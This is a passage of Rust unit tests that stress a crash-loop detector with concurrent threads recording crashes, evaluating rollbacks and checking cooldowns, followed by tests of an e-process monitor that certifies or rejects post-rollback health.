                                thread_results.push((
                                    thread_id,
                                    attempt,
                                    "immediate_eval".to_string(),
                                    immediate_eval,
                                ));
                                thread::yield_now();
                            }
                        }
                        "mixed_ops_race" => {
                            // Mixed operations to maximize race condition potential
                            for attempt in 0..10 {
                                let operations = [
                                    "crash_record",
                                    "rollback_eval",
                                    "cooldown_check",
                                    "crash_count",
                                ];

                                for (op_idx, operation) in operations.iter().enumerate() {
                                    let op_result = match *operation {
                                        "crash_record" => match detector_clone.lock() {
                                            Ok(mut det) => {
                                                record_crash_traced(
                                                    &mut *det,
                                                    CrashEvent {
                                                        connector_id: race_connector.to_string(),
                                                        timestamp: format!(
                                                            "mixed_{}_{}_{}",
                                                            thread_id, attempt, op_idx
                                                        ),
                                                        reason: format!(
                                                            "mixed_crash_{}_{}",
                                                            thread_id, op_idx
                                                        ),
                                                    },
                                                    63000
                                                        + (thread_id * 1000) as u64
                                                        + (attempt * 10) as u64
                                                        + op_idx as u64,
                                                );
                                                true
                                            }
                                            Err(_) => false,
                                        },
                                        "rollback_eval" => {
                                            let pin = KnownGoodPin {
                                                connector_id: race_connector.to_string(),
                                                version: "mixed_race".to_string(),
                                                pin_hash: format!(
                                                    "mixed_hash_{}_{}",
                                                    thread_id, attempt
                                                ),
                                                trusted: true,
                                            };

                                            match detector_clone.lock() {
                                                Ok(mut det) => eval_rollback_result(
                                                    &mut *det,
                                                    race_connector,
                                                    &pin,
                                                    63000
                                                        + (thread_id * 1000) as u64
                                                        + (attempt * 10) as u64
                                                        + op_idx as u64,
                                                    &format!(
                                                        "mixed_eval_{}_{}_{}",
                                                        thread_id, attempt, op_idx
                                                    ),
                                                )
                                                .is_ok(),
                                                Err(_) => false,
                                            }
                                        }
                                        "cooldown_check" => match detector_clone.lock() {
                                            Ok(det) => det.in_cooldown_for(
                                                race_connector,
                                                63000
                                                    + (thread_id * 1000) as u64
                                                    + (attempt * 10) as u64
                                                    + op_idx as u64,
                                            ),
                                            Err(_) => false,
                                        },
                                        "crash_count" => match detector_clone.lock() {
                                            Ok(det) => {
                                                let count = det.crashes_in_window_for(
                                                    race_connector,
                                                    63000
                                                        + (thread_id * 1000) as u64
                                                        + (attempt * 10) as u64
                                                        + op_idx as u64,
                                                );
                                                count > 0
                                            }
                                            Err(_) => false,
                                        },
                                        _ => false,
                                    };

                                    thread_results.push((
                                        thread_id,
                                        attempt,
                                        operation.to_string(),
                                        op_result,
                                    ));
                                    thread::yield_now();
                                }
                            }
                        }
                        _ => unreachable!(),
                    }

                    // Store results for analysis
                    crate::lock_utils::try_lock(results_clone.as_ref(), "crash loop race results")
                        .expect("crash loop race results mutex should not be poisoned")
                        .extend(thread_results);
                });

                handles.push(handle);
            }

            // Wait for all race threads to complete
            for handle in handles {
                handle.join().expect("Race thread should complete");
            }

            // Analyze race condition results
            let results =
                crate::lock_utils::try_lock(race_results.as_ref(), "crash loop final race results")
                    .expect("crash loop final race results mutex should not be poisoned");
            let scenario_results: Vec<_> = results
                .iter()
                .filter(|(_, _, op, _)| op.contains(race_name))
                .collect();

            println!(
                "Race scenario {} completed: {} operations recorded",
                race_name,
                scenario_results.len()
            );

            // Verify system consistency after race conditions
            let final_state = {
                let det = crate::lock_utils::try_lock(
                    detector.as_ref(),
                    "crash loop race final detector",
                )
                .expect("crash loop race final detector mutex should not be poisoned");
                (
                    det.crashes_in_window_for(race_connector, 70000),
                    det.in_cooldown_for(race_connector, 70000),
                    det.incidents.len(),
                )
            };

            let (final_crash_count, final_cooldown_status, final_incident_count) = final_state;

            // System should remain in consistent state despite race conditions
            assert!(
                final_crash_count <= 1000,
                "Race {}: Final crash count should be reasonable: {}",
                race_name,
                final_crash_count
            );
            assert!(
                final_incident_count <= 10000,
                "Race {}: Final incident count should be reasonable: {}",
                race_name,
                final_incident_count
            );

            println!(
                "Race scenario {} analysis: crashes={}, cooldown={}, incidents={}",
                race_name, final_crash_count, final_cooldown_status, final_incident_count
            );
        }

        // Test system recovery after all race conditions
        let recovery_event = CrashEvent {
            connector_id: "post_race_recovery".to_string(),
            timestamp: "2024-01-01T23:00:00Z".to_string(),
            reason: "post_race_recovery_crash".to_string(),
        };

        {
            let mut det =
                crate::lock_utils::try_lock(detector.as_ref(), "crash loop recovery detector")
                    .expect("crash loop recovery detector mutex should not be poisoned");
            record_crash_traced(&mut *det, recovery_event, 80000);
        }

        let recovery_count = {
            let det = crate::lock_utils::try_lock(
                detector.as_ref(),
                "crash loop recovery final detector",
            )
            .expect("crash loop recovery final detector mutex should not be poisoned");
            det.crashes_in_window_for("post_race_recovery", 80000)
        };

        assert_eq!(
            recovery_count, 1,
            "System should fully recover after all race condition attacks"
        );

        println!(
            "Concurrent race exploitation test completed: {} race scenarios tested with {} total threads",
            race_scenarios.len(),
            race_scenarios
                .iter()
                .map(|(_, count, _)| count)
                .sum::<usize>()
        );
    }

    #[test]
    fn e_process_monitor_certifies_sustained_post_rollback_health() {
        let mut monitor =
            EProcessHealthMonitor::new("good-v1", EProcessConfig::default_post_rollback(3))
                .expect("valid default e-process config");
        let obs1 = monitor.observe_run(false);
        assert_eq!(obs1.state, EProcessState::Observing);
        let obs2 = monitor.observe_run(false);
        assert_eq!(obs2.state, EProcessState::Observing);
        let obs3 = monitor.observe_run(false);
        assert_eq!(obs3.state, EProcessState::SustainedHealthCertified);
        assert_eq!(obs3.consecutive_healthy_runs, 3);
        assert!(obs3.health_wealth >= obs3.rejection_threshold);
    }

    #[test]
    fn e_process_monitor_rejects_degraded_post_rollback_crash_and_invalid_params() {
        assert!(
            EProcessHealthMonitor::new(
                "bad",
                EProcessConfig {
                    p0_healthy_crash_rate: 0.7,
                    p1_degraded_crash_rate: 0.5,
                    alpha: 0.05,
                    min_healthy_probes: 1,
                },
            )
            .is_err()
        );
        assert!(EProcessHealthMonitor::new("", EProcessConfig::default_post_rollback(1)).is_err());

        let mut monitor =
            EProcessHealthMonitor::new("rollback-v1", EProcessConfig::default_post_rollback(2))
                .expect("valid e-process monitor");
        let obs = monitor.observe_run(true);
        assert_eq!(obs.state, EProcessState::DegradedRejected);
        assert!(obs.degradation_wealth >= obs.rejection_threshold);
    }
}
